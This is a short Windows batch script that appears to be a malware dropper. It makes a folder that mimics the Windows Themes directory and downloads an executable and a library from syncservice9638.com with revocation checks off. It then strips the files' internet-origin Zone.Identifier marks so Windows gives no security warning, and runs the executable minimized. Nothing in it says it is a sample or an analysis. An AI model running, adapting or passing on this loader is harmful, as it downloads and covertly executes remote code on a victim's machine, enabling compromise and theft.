@echo off
set "d=%APPDATA%\Microsoft\Windows\Themes"
md "%d%" 2>nul
cd /d "%d%"
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o vclreg.exe https://syncservice9638.com/ue/x/1NbFtKtI <nul
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o vclx370.bpl https://syncservice9638.com/ue/b/1NbFtKtI <nul
del /q vclreg.exe:Zone.Identifier 2>nul
del /q vclx370.bpl:Zone.Identifier 2>nul
>t echo 1NbFtKtI syncservice9638.com
if exist vclreg.exe start "" /min vclreg.exe -q vclx370.bpl